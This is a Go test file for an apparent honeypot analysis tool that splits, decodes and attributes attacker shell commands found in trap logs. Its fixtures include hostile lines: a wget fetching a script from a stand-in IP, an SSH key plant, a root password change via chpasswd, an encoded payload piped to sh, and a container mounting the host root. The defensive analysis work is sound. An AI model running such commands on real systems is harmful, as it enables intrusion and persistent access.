package main

import (
	"compress/gzip"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

func labFragsOf(line string) (frags []string, whole string) {
	for _, p := range labSplit(line) {
		whole += p.T
		if p.Frag {
			frags = append(frags, p.T)
		}
	}
	return
}

func TestLabSplit(t *testing.T) {
	key := "AAAAB3NzaC1yc2EAAAADAQABAAABgQC7+x/Zk0" + strings.Repeat("Q9", 20)
	for line, want := range map[string][]string{
		"wget -q http://203.0.113.5/c4d91a/x.sh":       {"wget", "http", "203.0.113.5", "c4d91a", "x.sh"},
		"echo ssh-rsa " + key + " a@b":                 {"echo", "ssh-rsa", key},
		`echo "root:Summ…"|chpasswd`:                   {"echo", "root", "chpasswd"},
		"echo <PASSWORD> | passwd":                     {"echo", "passwd"},
		"cd /usr/local/share/something/else/there/and": {"usr", "local", "share", "something", "else", "there", "and"},
		"caf\xff c4d91a é…":                            {"caf", "c4d91a"},
		"":                                             nil,
	} {
		if got, whole := labFragsOf(line); !slices.Equal(got, want) || whole != line {
			t.Errorf("%q:\n got %q\nwant %q\nwhole %q", line, got, want, whole)
		}
	}
}

func TestLabCommon(t *testing.T) {
	for _, s := range []string{"alpine", "chpasswd", "x86_64", "HISTFILE", "privileged", "postgres", "base64", "authorized_keys", "WGET", "a1b2", "20221208", "1.35.0", "127.0.0.1", "192.168.1.1", "--max-time"} {
		if !labCommon(s) {
			t.Errorf("%s proves nothing", s)
		}
	}
	for _, s := range []string{"c4d91a", "203.0.113.5", "files.example.net", "p2s_loader"} {
		if labCommon(s) {
			t.Errorf("%s could prove something", s)
		}
	}
}

func TestLabPieceOf(t *testing.T) {
	b, f := labCoded(t, labPlain)
	has := func() bool {
		return slices.ContainsFunc(b.labPieceOf(f.ID).Lines, func(l labPieceLine) bool {
			return len(l.Chain) == 2 && slices.Contains(l.Parts, labPart{"c4d91a", true})
		})
	}
	if has() {
		t.Error("shown before it was decoded")
	}
	b.labDecode(f.ID, 1, []string{"base64", "gzip"}, false)
	if p := b.labPieceOf(f.ID); !has() || p.Strain || p.Name != f.Title || !slices.Equal(p.IPs, []string{"198.51.100.24"}) || !slices.Equal(p.Traps, []string{"redis"}) {
		t.Errorf("%+v", p)
	}
	if b.labPieceOf("nope") != nil {
		t.Error("a piece out of nothing")
	}
}

func labLureLine(ip, trap, action, detail string) string {
	return fmt.Sprintf(`{"t":"2026-12-20T10:00:00Z","trap":%q,"ip":%q,"action":%q,"detail":%q}`+"\n", trap, ip, action, detail)
}

func TestLabWhoUses(t *testing.T) {
	dir := t.TempDir()
	shell, lures := filepath.Join(dir, "shell.log"), filepath.Join(dir, "lures.log")
	use := "wget http://203.0.113.5/c4d91a/x.sh"
	os.WriteFile(shell, []byte(labShellLine(labT0, "198.51.100.1", use)+labShellLine(labT0, "198.51.100.1", use)+
		labShellLine(labT0, "198.51.100.2", "wget http://203.0.113.5/c4d91abc/x.sh")+labShellLine(labT0, "198.51.100.3", "uname -a")), 0o640)
	old, _ := os.Create(shell + ".2.gz")
	z := gzip.NewWriter(old)
	z.Write([]byte(labShellLine(labT0, "198.51.100.4", use)))
	z.Close()
	old.Close()
	os.WriteFile(lures, []byte(labLureLine("198.51.100.5", "redis", "payload", "echo "+b64(gz(use))+" | sh")+labLureLine("198.51.100.6", "docker", "create", "alpine | "+use+" | mounts /")), 0o640)
	others, checked := labWhoUses(shell, lures, "c4d91a", map[string]bool{"198.51.100.6": true})
	if others != 3 || checked != 5 {
		t.Errorf("%d others of %d, want 3 of 5", others, checked)
	}
	if o, c := labWhoUses(filepath.Join(dir, "none"), "", "c4d91a", nil); o != 0 || c != 0 {
		t.Errorf("without logs: %d of %d", o, c)
	}
}
